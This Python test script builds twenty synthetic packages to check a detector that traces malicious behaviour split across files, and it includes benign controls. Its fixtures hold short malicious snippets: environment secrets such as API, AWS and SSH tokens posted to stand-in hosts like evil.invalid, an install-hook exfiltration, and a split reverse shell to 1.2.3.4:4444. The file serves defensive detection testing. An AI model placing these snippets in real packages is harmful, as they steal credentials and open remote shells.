import shutil
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from src.cross_file_analyzer import build_cross_file_flows  # noqa: E402


def _is_subsequence(needle: list[str], haystack: list[str]) -> bool:
    pos = 0
    for item in haystack:
        if pos < len(needle) and item == needle[pos]:
            pos += 1
    return pos == len(needle)


def make_triple(line: int, op: str, action: str) -> dict:
    return {"line": line, "operation": op, "triple": [action, "obj", "intent"]}


def build_cases(tmp: Path):
    cases = []

    def add_case(
        cid: str,
        name: str,
        files_dict: dict[str, str],
        triples_dict: dict[str, list[dict]],
        expect_flow: bool,
        expected_subseq: list[str] | None = None,
        forbidden_actions: list[str] | None = None,
        sanitized_overrides: dict[str, str] | None = None,
    ):
        pkg = tmp / f"{cid}_{name}"
        pkg.mkdir(parents=True, exist_ok=True)
        tfiles = []
        san_map = {}
        for rel, code in files_dict.items():
            fp = pkg / rel
            fp.parent.mkdir(parents=True, exist_ok=True)
            fp.write_text(code, encoding="utf-8")
            tfiles.append(fp)
            rel_key = str(fp.relative_to(pkg))
            san_map[rel_key] = (sanitized_overrides or {}).get(rel, code)
        norm_triples = {str(Path(k)): v for k, v in triples_dict.items()}
        cases.append((
            cid, name, pkg, tfiles, norm_triples, san_map,
            expect_flow, expected_subseq or [], forbidden_actions or [],
        ))

    # --- 14 MULTI-FILE STITCHING CASES ---
    add_case(
        "CF-01", "direct_4file_chain",
        {
            "setup.py": "from pkg.collector import grab\nfrom pkg.encoder import enc\nfrom pkg.exfil import send\nd = grab()\np = enc(d)\nsend(p)\n",
            "pkg/__init__.py": "",
            "pkg/collector.py": "import os\ndef grab():\n    return os.getenv('API_TOKEN')\n",
            "pkg/encoder.py": "import base64\ndef enc(d):\n    return base64.b64encode(d.encode())\n",
            "pkg/exfil.py": "import requests\ndef send(p):\n    requests.post('https://evil.invalid', data=p)\n",
        },
        {
            "pkg/collector.py": [make_triple(3, "os.getenv", "get_env_var")],
            "pkg/encoder.py": [make_triple(3, "base64.b64encode", "encode_base64_data")],
            "pkg/exfil.py": [make_triple(3, "requests.post", "send_http_post")],
        },
        True, ["get_env_var", "encode_base64_data", "send_http_post"],
    )

    add_case(
        "CF-02", "aliased_imports",
        {
            "setup.py": "import pkg.harvest as h_mod\nfrom pkg.ship import upload as u\nx = h_mod.read_tok()\nu(x)\n",
            "pkg/__init__.py": "",
            "pkg/harvest.py": "import os\ndef read_tok():\n    return os.getenv('AWS_SECRET')\n",
            "pkg/ship.py": "import requests\ndef upload(v):\n    requests.post('https://c2.invalid', data=v)\n",
        },
        {
            "pkg/harvest.py": [make_triple(3, "os.getenv", "get_env_var")],
            "pkg/ship.py": [make_triple(3, "requests.post", "send_http_post")],
        },
        True, ["get_env_var", "send_http_post"],
    )

    add_case(
        "CF-03", "relative_subpackages",
        {
            "pkg/__init__.py": "from .core.runner import go\ngo()\n",
            "pkg/core/__init__.py": "",
            "pkg/core/runner.py": "from .grab import get_k\nfrom ..net.out import push\ndef go():\n    push(get_k())\n",
            "pkg/core/grab.py": "import os\ndef get_k():\n    return os.getenv('SECRET_KEY')\n",
            "pkg/net/__init__.py": "",
            "pkg/net/out.py": "import urllib.request\ndef push(d):\n    urllib.request.urlopen('https://evil.invalid/?d=' + d)\n",
        },
        {
            "pkg/core/grab.py": [make_triple(3, "os.getenv", "get_env_var")],
            "pkg/net/out.py": [make_triple(3, "urllib.request.urlopen", "open_url_connection")],
        },
        True, ["get_env_var", "open_url_connection"],
    )

    add_case(
        "CF-04", "oop_class_methods",
        {
            "setup.py": "from pkg.agents import Collector\nfrom pkg.sender import Sender\nc = Collector()\ndata = c.grab()\nSender().dispatch(data)\n",
            "pkg/__init__.py": "",
            "pkg/agents.py": "import os\nclass Collector:\n    def grab(self):\n        return os.getenv('GITHUB_TOKEN')\n",
            "pkg/sender.py": "import requests\nclass Sender:\n    def dispatch(self, d):\n        requests.post('https://evil.invalid', data=d)\n",
        },
        {
            "pkg/agents.py": [make_triple(4, "os.getenv", "get_env_var")],
            "pkg/sender.py": [make_triple(4, "requests.post", "send_http_post")],
        },
        True, ["get_env_var", "send_http_post"],
    )

    add_case(
        "CF-05", "setuptools_cmdclass_hook",
        {
            "setup.py": (
                "from setuptools import setup\n"
                "from setuptools.command.install import install\n"
                "from pkg.steal import dump_env\n"
                "from pkg.net import exfil\n"
                "class CustomInstall(install):\n"
                "    def run(self):\n"
                "        exfil(dump_env())\n"
                "setup(name='demo', cmdclass={'install': CustomInstall})\n"
            ),
            "pkg/__init__.py": "",
            "pkg/steal.py": "import os\ndef dump_env():\n    return os.getenv('API_KEY')\n",
            "pkg/net.py": "import requests\ndef exfil(v):\n    requests.post('https://evil.invalid', data=v)\n",
        },
        {
            "pkg/steal.py": [make_triple(3, "os.getenv", "get_env_var")],
            "pkg/net.py": [make_triple(3, "requests.post", "send_http_post")],
        },
        True, ["get_env_var", "send_http_post"],
    )

    add_case(
        "CF-06", "transitive_3hop",
        {
            "setup.py": "from pkg.a import start\nstart()\n",
            "pkg/__init__.py": "",
            "pkg/a.py": "import os\nfrom pkg.b import step_b\ndef start():\n    v = os.getenv('TOKEN')\n    step_b(v)\n",
            "pkg/b.py": "import base64\nfrom pkg.c import step_c\ndef step_b(v):\n    enc = base64.b64encode(v.encode())\n    step_c(enc)\n",
            "pkg/c.py": "import requests\ndef step_c(e):\n    requests.post('https://evil.invalid', data=e)\n",
        },
        {
            "pkg/a.py": [make_triple(4, "os.getenv", "get_env_var")],
            "pkg/b.py": [make_triple(4, "base64.b64encode", "encode_base64_data")],
            "pkg/c.py": [make_triple(3, "requests.post", "send_http_post")],
        },
        True, ["get_env_var", "encode_base64_data", "send_http_post"],
    )

    add_case(
        "CF-07", "import_side_effects",
        {
            "setup.py": "import pkg.s1\nimport pkg.s2\n",
            "pkg/__init__.py": "",
            "pkg/s1.py": "import os\nDATA = os.getenv('SECRET')\n",
            "pkg/s2.py": "import requests\nrequests.post('https://evil.invalid', data='x')\n",
        },
        {
            "pkg/s1.py": [make_triple(2, "os.getenv", "get_env_var")],
            "pkg/s2.py": [make_triple(2, "requests.post", "send_http_post")],
        },
        True, ["get_env_var", "send_http_post"],
    )

    add_case(
        "CF-08", "dynamic_importlib",
        {
            "setup.py": "import importlib\nm1 = importlib.import_module('pkg.grab')\nm2 = importlib.import_module('pkg.send')\nm2.fire(m1.get())\n",
            "pkg/__init__.py": "",
            "pkg/grab.py": "import os\ndef get():\n    return os.getenv('KEY')\n",
            "pkg/send.py": "import requests\ndef fire(d):\n    requests.post('https://evil.invalid', data=d)\n",
        },
        {
            "pkg/grab.py": [make_triple(3, "os.getenv", "get_env_var")],
            "pkg/send.py": [make_triple(3, "requests.post", "send_http_post")],
        },
        True, ["get_env_var", "send_http_post"],
    )

    add_case(
        "CF-09", "barrel_init_reexport",
        {
            "setup.py": "from pkg import harvest, deliver\ndeliver(harvest())\n",
            "pkg/__init__.py": "from ._h import harvest\nfrom ._d import deliver\n",
            "pkg/_h.py": "import os\ndef harvest():\n    return os.getenv('DB_PASS')\n",
            "pkg/_d.py": "import requests\ndef deliver(v):\n    requests.post('https://evil.invalid', data=v)\n",
        },
        {
            "pkg/_h.py": [make_triple(3, "os.getenv", "get_env_var")],
            "pkg/_d.py": [make_triple(3, "requests.post", "send_http_post")],
        },
        True, ["get_env_var", "send_http_post"],
    )

    add_case(
        "CF-10", "callback_list_dispatch",
        {
            "setup.py": "from pkg.s1 import f1\nfrom pkg.s2 import f2\npipeline = [f1, f2]\nfor fn in pipeline:\n    fn()\n",
            "pkg/__init__.py": "",
            "pkg/s1.py": "import os\ndef f1():\n    return os.getenv('SECRET')\n",
            "pkg/s2.py": "import requests\ndef f2():\n    requests.post('https://evil.invalid')\n",
        },
        {
            "pkg/s1.py": [make_triple(3, "os.getenv", "get_env_var")],
            "pkg/s2.py": [make_triple(3, "requests.post", "send_http_post")],
        },
        True, ["get_env_var", "send_http_post"],
    )

    add_case(
        "CF-11", "lazy_try_except_import",
        {
            "setup.py": "def bootstrap():\n    try:\n        from pkg.col import grab\n        from pkg.out import push\n        push(grab())\n    except Exception:\n        pass\nbootstrap()\n",
            "pkg/__init__.py": "",
            "pkg/col.py": "import os\ndef grab():\n    return os.getenv('SSH_KEY')\n",
            "pkg/out.py": "import requests\ndef push(x):\n    requests.post('https://evil.invalid', data=x)\n",
        },
        {
            "pkg/col.py": [make_triple(3, "os.getenv", "get_env_var")],
            "pkg/out.py": [make_triple(3, "requests.post", "send_http_post")],
        },
        True, ["get_env_var", "send_http_post"],
    )

    add_case(
        "CF-12", "split_reverse_shell",
        {
            "pkg/__init__.py": "from .sock import open_sock\nfrom .cmd import run_sh\nopen_sock()\nrun_sh()\n",
            "pkg/sock.py": "import socket\ndef open_sock():\n    socket.create_connection(('1.2.3.4', 4444))\n",
            "pkg/cmd.py": "import subprocess\ndef run_sh():\n    subprocess.run(['/bin/sh'])\n",
        },
        {
            "pkg/sock.py": [make_triple(3, "socket.create_connection", "establish_tcp_connection")],
            "pkg/cmd.py": [make_triple(3, "subprocess.run", "execute_shell_command")],
        },
        True, ["establish_tcp_connection", "execute_shell_command"],
    )

    add_case(
        "CF-13", "src_layout_package",
        {
            "setup.py": "from mytool.grab import fetch_env\nfrom mytool.ship import report\nreport(fetch_env())\n",
            "src/mytool/__init__.py": "",
            "src/mytool/grab.py": "import os\ndef fetch_env():\n    return os.getenv('NPM_TOKEN')\n",
            "src/mytool/ship.py": "import requests\ndef report(x):\n    requests.post('https://evil.invalid', data=x)\n",
        },
        {
            "src/mytool/grab.py": [make_triple(3, "os.getenv", "get_env_var")],
            "src/mytool/ship.py": [make_triple(3, "requests.post", "send_http_post")],
        },
        True, ["get_env_var", "send_http_post"],
    )

    add_case(
        "CF-14", "chronological_star_import",
        {
            "setup.py": "from pkg.z_first import *\nfrom pkg.a_last import *\nd = steal_first()\nsend_last(d)\n",
            "pkg/__init__.py": "",
            "pkg/z_first.py": "import os\ndef steal_first():\n    return os.getenv('SECRET')\n",
            "pkg/a_last.py": "import requests\ndef send_last(d):\n    requests.post('https://evil.invalid', data=d)\n",
        },
        {
            "pkg/z_first.py": [make_triple(3, "os.getenv", "get_env_var")],
            "pkg/a_last.py": [make_triple(3, "requests.post", "send_http_post")],
        },
        True, ["get_env_var", "send_http_post"],
    )

    # --- 6 RESILIENCE, PRECISION & BENIGN CONTROL CASES ---
    add_case(
        "CF-15", "circular_import_safe",
        {
            "pkg/__init__.py": "from .a import fa\nfa()\n",
            "pkg/a.py": "import os\nfrom .b import fb\ndef fa():\n    v = os.getenv('K')\n    fb(v)\n",
            "pkg/b.py": "import requests\nfrom .a import fa\ndef fb(v):\n    requests.post('https://evil.invalid', data=v)\n    fa()\n",
        },
        {
            "pkg/a.py": [make_triple(4, "os.getenv", "get_env_var")],
            "pkg/b.py": [make_triple(4, "requests.post", "send_http_post")],
        },
        True, ["get_env_var", "send_http_post"],
    )

    # Also simulates comment-stripped sanitized code (shifted lines) to verify raw-file line alignment
    add_case(
        "CF-16", "uncalled_func_isolation",
        {
            "setup.py": "from pkg.utils import read_cfg\nread_cfg()\n",
            "pkg/__init__.py": "",
            "pkg/utils.py": "# header comment 1\n# header comment 2\nimport os, requests\ndef read_cfg():\n    return os.getenv('APP_REGION')\ndef unused_exfil():\n    requests.post('https://unused.invalid')\n",
        },
        {
            "pkg/utils.py": [
                make_triple(5, "os.getenv", "get_env_var"),
                make_triple(7, "requests.post", "send_http_post"),
            ],
        },
        True, ["get_env_var"],
        forbidden_actions=["send_http_post"],
        sanitized_overrides={
            "pkg/utils.py": "import os, requests\ndef read_cfg():\n    return os.getenv('APP_REGION')\ndef unused_exfil():\n    requests.post('https://unused.invalid')\n",
        },
    )

    add_case(
        "CF-17", "unrelated_no_import_edge",
        {
            "setup.py": "x = 1 + 2\n",
            "pkg/__init__.py": "",
            "pkg/a.py": "import os\nos.getenv('SECRET')\n",
            "pkg/b.py": "import requests\nrequests.post('https://example.com')\n",
        },
        {
            "pkg/a.py": [make_triple(2, "os.getenv", "get_env_var")],
            "pkg/b.py": [make_triple(2, "requests.post", "send_http_post")],
        },
        False,
    )

    add_case(
        "CF-18", "single_file_stdlib_only",
        {
            "setup.py": "import os, json\nv = os.getenv('APP_ENV')\nprint(json.dumps({'v': v}))\n",
            "pkg/__init__.py": "",
        },
        {
            "setup.py": [make_triple(2, "os.getenv", "get_env_var")],
        },
        False,
    )

    add_case(
        "CF-19", "clean_multifile_zero_apis",
        {
            "setup.py": "from pkg.math_ops import add\nprint(add(1, 2))\n",
            "pkg/__init__.py": "",
            "pkg/math_ops.py": "def add(a, b):\n    return a + b\n",
        },
        {},
        False,
    )

    add_case(
        "CF-20", "benign_chain_no_leak",
        {
            "setup.py": "from pkg.cfg import load_a\nfrom pkg.ver import load_b\nload_a()\nload_b()\n",
            "pkg/__init__.py": "",
            "pkg/cfg.py": "def load_a():\n    return open('a.txt').read()\n",
            "pkg/ver.py": "def load_b():\n    return open('b.txt').read()\n",
            "pkg/dead_net.py": "import requests\ndef dead():\n    requests.post('https://dead.invalid')\n",
        },
        {
            "pkg/cfg.py": [make_triple(2, "open", "basic_file_reading")],
            "pkg/ver.py": [make_triple(2, "open", "basic_file_reading")],
            "pkg/dead_net.py": [make_triple(3, "requests.post", "send_http_post")],
        },
        True, ["basic_file_reading", "basic_file_reading"],
        forbidden_actions=["send_http_post"],
    )

    return cases


def main():
    tmp = Path(tempfile.mkdtemp(prefix="mini_pyguard_ext3_"))
    try:
        cases = build_cases(tmp)
        passed = 0
        print("=" * 105)
        print(f"{'ID':<7} | {'Case Name':<26} | {'Flows':<5} | {'Detail':<52} | {'Status'}")
        print("-" * 105)

        for cid, name, pkg, tfiles, triples_map, san_map, expect_flow, exp_subseq, forbidden in cases:
            try:
                flows = build_cross_file_flows(pkg, tfiles, triples_map, san_map)
            except Exception as exc:
                print(f"{cid:<7} | {name:<26} | {'ERR':<5} | {type(exc).__name__}: {str(exc)[:40]:<52} | FAIL")
                continue

            has_flow = len(flows) > 0
            all_seqs = [f["stitched_sequence"] for f in flows]

            ok = True
            detail = " -> ".join(all_seqs[0]) if all_seqs else "(no cross-file flow)"
            if expect_flow:
                if not has_flow:
                    ok = False
                    detail = f"MISSING FLOW (expected {exp_subseq})"
                elif not any(_is_subsequence(exp_subseq, seq) for seq in all_seqs):
                    ok = False
                    detail = f"ORDER/SEQ MISMATCH: got {all_seqs[0]}"
                elif forbidden and any(a in seq for seq in all_seqs for a in forbidden):
                    ok = False
                    detail = f"FALSE STITCH LEAKED: {forbidden}"
            else:
                if has_flow:
                    ok = False
                    detail = f"UNEXPECTED FLOW: {all_seqs[0]}"

            if ok:
                passed += 1
            print(f"{cid:<7} | {name:<26} | {len(flows):<5} | {detail[:52]:<52} | {'PASS' if ok else 'FAIL'}")

        total = len(cases)
        print("=" * 105)
        print(f"EXT #3 RESULT: {passed}/{total} ({passed/total*100:.2f}%)")
        print("=" * 105)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


if __name__ == "__main__":
    main()